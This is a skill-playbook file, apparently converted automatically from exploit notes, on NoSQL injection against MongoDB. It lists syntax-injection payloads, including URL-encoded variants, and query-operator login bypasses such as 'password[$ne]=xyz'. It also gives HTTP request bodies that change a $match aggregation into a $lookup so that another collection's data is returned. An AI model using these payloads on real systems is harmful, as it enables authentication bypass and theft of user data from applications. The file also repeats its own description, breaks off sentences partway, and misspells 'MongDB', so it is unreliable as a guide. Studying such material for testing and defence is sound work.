---
id: challenge-nosql-injection-4f3517
name: nosql injection
description: If the web application uses MongDB, you might be able to fetch the user's information. It allows you to bypass authentication. Syntax Below are the payloads to syntax injection. Don’t forget to try the URL-encoded payloads. test||1==1 test%7C%7C1%3D%3D1 test||1==1// test%7C%7C1%3D%3D1%2F%2F test||1==1%00 test%7C%7C1%3D%3D1%2500 test||1==1\u0000 test%7C%7C1%3D%3D1%5Cu0000 test||'1==1 test%7C%7C%271%3D%3D1 test||'1'=='1' test%7C%7C%271%27%3D%3D%271%27 test||'1'=='1 test%7C%7C%271%27%3D%3D%271 test'||1||' test%27%7c%7c%31%7c%7c%27 admin' && this.password!=' admin'+%26%26+this.password!%3d' Operat
category: pwn
triggers: [nosql injection, general, unknown, nosql, injection]
tools: [john]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-d0ef0fbd39c4
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# nosql injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-d0ef0fbd39c4.json` (`TECH-B4631E486D772CF7`)
**Source validation:** `imported`

## When to use

- nosql injection
- general
- Unknown

## Steps

### 1. Mongo

If the web application uses MongDB, you might be able to fetch the user's information. It allows you to bypass authentication. Syntax Below are the payloads to syntax injection. Don’t forget to try the URL-encoded payloads. test||1==1 test%7C%7C1%3D%3D1 test||1==1// test%7C%7C1%3D%3D1%2F%2F test||1==1%00 test%7C%7C1%3D%3D1%2500 test||1==1\u0000 test%7C%7C1%3D%3D1%5Cu0000 test||'1==1 test%7C%7C%271%3D%3D1 test||'1'=='1' test%7C%7C%271%27%3D%3D%271%27 test||'1'=='1 test%7C%7C%271%27%3D%3D%271 test

```bash
/?username=admin&password[$ne]=xyz
/?username[$ne]=admin&role=guest
/?id[$gt]=1&username=john
```

### 2. Retrieve Another Document (MongoDB)

If the website uses MongoDB and uses $match aggregation to fetch documents, we can change the aggregation to $lookup for joining another document and get desired information from the document. First, check if the $match operator is used in the website. As above, the website uses $match aggregator to fetch data from the "products" document, so we can change this as the following. Assume both the "products" and "users" document have an "id" field. Then send this request. We can retrieve values in

```bash
POST /products HTTP/1.1
...

{
    "$match": {
        "sold": false
    }
}
```

### 3. Retrieve Another Document (MongoDB) (command 2)

If the website uses MongoDB and uses $match aggregation to fetch documents, we can change the aggregation to $lookup for joining another document and get desired information from the document. First, check if the $match operator is used in the website. As above, the website uses $match aggregator to fetch data from the "products" document, so we can change this as the following. Assume both the "products" and "users" document have an "id" field. Then send this request. We can retrieve values in

```bash
POST /users HTTP/1.1
...

{
    "$lookup": {
        "from": "users",
        "localField": "id",
        "foreignField": "id",
        "as": "test"
    }
}
```

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
